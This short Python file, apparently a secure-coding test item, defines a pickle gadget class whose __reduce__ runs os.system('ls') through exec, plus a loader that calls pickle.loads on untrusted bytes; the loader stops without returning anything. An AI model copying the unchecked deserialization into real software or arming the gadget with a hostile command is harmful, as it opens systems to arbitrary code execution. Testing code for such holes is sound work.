import pickle


class Payload(object):
    def __reduce__(self):
        return exec, ('import os;os.system("ls")',)


def makePickleData(payload: Payload):
    '''
    Get serialized data from the payload object and serialize it before returning it
    '''
    data = pickle.dumps(payload)
    return data

def getPickleData(data: bytes):
    '''
    Get serialized data from the payload object and deserialize it before returning it
    '''
    payload = pickle.loads(data)